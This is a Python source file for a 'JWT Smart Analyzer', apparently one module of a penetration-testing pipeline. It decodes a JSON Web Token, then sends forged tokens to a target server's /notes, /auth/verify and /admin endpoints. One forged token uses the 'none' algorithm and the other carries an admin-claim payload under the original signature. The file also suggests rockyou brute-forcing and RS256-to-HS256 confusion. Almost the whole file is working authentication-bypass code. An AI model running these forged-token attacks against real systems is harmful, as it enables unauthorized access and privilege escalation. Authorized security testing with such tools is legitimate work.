#!/usr/bin/env python3
"""
Core module: JWT Smart Analyzer
Analyzes JWT tokens: decodes payload, checks algorithm, tests none alg,
tests payload forgery, determines if secret is server-side.
Integrated into main pipeline after static analysis.
"""
import base64
import json
import sys
from pathlib import Path
from typing import Dict, List, Optional

import requests
from rich.console import Console
from rich.table import Table

console = Console()


class JWTSmartAnalyzer:
    """Analyzes JWT tokens for vulnerabilities."""

    def __init__(self, base_url: str = "", token: Optional[str] = None,
                 timeout: int = 10):
        self.base_url = base_url.rstrip("/") if base_url else ""
        if self.base_url and not self.base_url.endswith("/api"):
            self.base_url = f"{self.base_url}/api"
        self.token = token
        self.timeout = timeout
        self.results: Dict = {
            "decoded": {},
            "algorithm": "",
            "vulnerabilities": [],
            "forgery_tests": [],
            "conclusion": "",
        }

    def decode_token(self, token: Optional[str] = None) -> Dict:
        """Decodes JWT without verification."""
        tok = token or self.token
        if not tok:
            console.print("[red][!] No token provided[/red]")
            return {}

        parts = tok.split(".")
        if len(parts) != 3:
            console.print("[red][!] Invalid JWT format (need 3 parts)[/red]")
            return {}

        # Header
        try:
            header = json.loads(base64.urlsafe_b64decode(parts[0] + "=="))
        except Exception as e:
            header = {"error": str(e)}

        # Payload
        try:
            payload = json.loads(base64.urlsafe_b64decode(parts[1] + "=="))
        except Exception as e:
            payload = {"error": str(e)}

        self.results["decoded"] = {"header": header, "payload": payload}
        self.results["algorithm"] = header.get("alg", "unknown")

        console.print(f"\n[bold cyan][1/4] JWT Decoded[/bold cyan]")
        console.print(f"  Algorithm: [bold]{header.get('alg', 'unknown')}[/bold]")
        console.print(f"  Type: {header.get('typ', 'unknown')}")
        console.print(f"  Payload keys: {list(payload.keys())}")
        for k, v in payload.items():
            console.print(f"    {k}: {v}")

        return {"header": header, "payload": payload}

    def test_none_algorithm(self, token: Optional[str] = None) -> bool:
        """Tests if server accepts 'none' algorithm."""
        tok = token or self.token
        if not tok:
            return False

        parts = tok.split(".")
        if len(parts) != 3:
            return False

        # Create token with alg=none and empty signature
        header = {"alg": "none", "typ": "JWT"}
        header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).rstrip(b"=")
        none_token = f"{header_b64.decode()}.{parts[1]}."

        console.print(f"\n[bold cyan][2/4] Testing 'none' algorithm[/bold cyan]")

        if not self.base_url:
            console.print("  [yellow]No base_url — cannot test[/yellow]")
            return False

        # Test on a protected endpoint
        for ep in ["/notes", "/auth/verify"]:
            r = self._req("GET", ep, token=none_token)
            if r and r.status_code in (200, 201):
                console.print(f"  [green][VULN][/green] Server accepts 'none' alg on {ep}!")
                self.results["vulnerabilities"].append({
                    "type": "none_algorithm",
                    "endpoint": ep,
                    "status": r.status_code,
                })
                return True
            else:
                status = r.status_code if r else "ERR"
                console.print(f"  [dim]{ep} → {status}[/dim]")

        return False

    def test_payload_forgery(self, token: Optional[str] = None,
                             forge_payload: Optional[Dict] = None) -> bool:
        """Tests if server accepts forged payload with same signature."""
        tok = token or self.token
        if not tok:
            return False

        parts = tok.split(".")
        if len(parts) != 3:
            return False

        if not forge_payload:
            forge_payload = {"admin": True, "role": "admin", "isAdmin": True}

        console.print(f"\n[bold cyan][3/4] Testing payload forgery[/bold cyan]")

        # Keep original signature, forge payload
        header_b64 = parts[0]
        new_payload_b64 = base64.urlsafe_b64encode(
            json.dumps(forge_payload).encode()
        ).rstrip(b"=").decode()
        signature = parts[2]
        forged_token = f"{header_b64}.{new_payload_b64}.{signature}"

        if not self.base_url:
            console.print("  [yellow]No base_url — cannot test[/yellow]")
            return False

        for ep in ["/notes", "/auth/verify", "/admin"]:
            r = self._req("GET", ep, token=forged_token)
            if r and r.status_code in (200, 201):
                console.print(f"  [green][VULN][/green] Forged payload accepted on {ep}!")
                self.results["vulnerabilities"].append({
                    "type": "payload_forgery",
                    "endpoint": ep,
                    "forged_payload": forge_payload,
                    "status": r.status_code,
                })
                return True
            else:
                status = r.status_code if r else "ERR"
                console.print(f"  [dim]{ep} → {status}[/dim]")

        self.results["forgery_tests"].append({
            "payload": forge_payload,
            "accepted": False,
        })
        return False

    def test_secret_crack_feasibility(self) -> Dict:
        """Analyzes if JWT secret is likely crackable."""
        console.print(f"\n[bold cyan][4/4] Secret crack feasibility[/bold cyan]")

        payload = self.results["decoded"].get("payload", {})
        alg = self.results["algorithm"]

        analysis = {
            "algorithm": alg,
            "payload_size": len(json.dumps(payload)),
            "likely_server_side": True,
            "recommendations": [],
        }

        if alg == "HS256":
            console.print("  Algorithm: HS256 (HMAC-SHA256)")
            console.print("  [yellow]Secret could be weak, but modern apps use strong secrets[/yellow]")
            analysis["recommendations"].append("Try rockyou.txt brute-force (low success rate)")
            analysis["recommendations"].append("Focus on other attacks: IDOR, SQLi, TOCTOU")
        elif alg == "RS256":
            console.print("  Algorithm: RS256 (RSA)")
            console.print("  [green]Cannot brute-force RSA private key[/green]")
            analysis["likely_server_side"] = True
            analysis["recommendations"].append("Try RS256→HS256 confusion attack")
            analysis["recommendations"].append("Focus on other attacks")
        elif alg == "none":
            console.print("  [red]Algorithm 'none' — VULNERABLE![/red]")
            analysis["likely_server_side"] = False
        else:
            console.print(f"  Algorithm: {alg} (unknown)")

        self.results["conclusion"] = analysis
        return analysis

    def _req(self, method: str, path: str, token: Optional[str] = None) -> Optional[requests.Response]:
        try:
            url = f"{self.base_url}{path}"
            h = {"Authorization": f"Bearer {token}"} if token else {}
            if method == "GET":
                return requests.get(url, headers=h, timeout=self.timeout)
            elif method == "POST":
                return requests.post(url, headers=h, json={}, timeout=self.timeout)
        except Exception:
            return None

    def run(self, token: Optional[str] = None) -> Dict:
        console.print(f"\n[bold magenta]=== JWT Smart Analysis ===[/bold magenta]")

        # Step 1: Decode
        self.decode_token(token)

        # Step 2: Test none algorithm
        self.test_none_algorithm(token)

        # Step 3: Test payload forgery
        self.test_payload_forgery(token)

        # Step 4: Analyze feasibility
        self.test_secret_crack_feasibility()

        return self.results

    def save_report(self, output_path: str) -> str:
        Path(output_path).parent.mkdir(parents=True, exist_ok=True)
        with open(output_path, "w") as f:
            json.dump(self.results, f, indent=2, default=str)
        console.print(f"\n[green]Report saved: {output_path}[/green]")
        return output_path

    def print_summary(self):
        table = Table(title="JWT Analysis Summary")
        table.add_column("Check", style="cyan")
        table.add_column("Result", style="green")
        table.add_row("Algorithm", self.results["algorithm"])
        table.add_row("Vulnerabilities", str(len(self.results["vulnerabilities"])))
        table.add_row("Conclusion", self.results["conclusion"].get("algorithm", "N/A") if isinstance(self.results["conclusion"], dict) else str(self.results["conclusion"]))
        console.print(table)


def run_from_cli():
    import argparse
    p = argparse.ArgumentParser(description="JWT smart analyzer")
    p.add_argument("--token", required=True, help="JWT token to analyze")
    p.add_argument("--base-url", default="")
    p.add_argument("--output", default="reports/jwt_analysis.json")
    args = p.parse_args()

    analyzer = JWTSmartAnalyzer(base_url=args.base_url, token=args.token)
    analyzer.run()
    analyzer.print_summary()
    analyzer.save_report(args.output)


if __name__ == "__main__":
    run_from_cli()
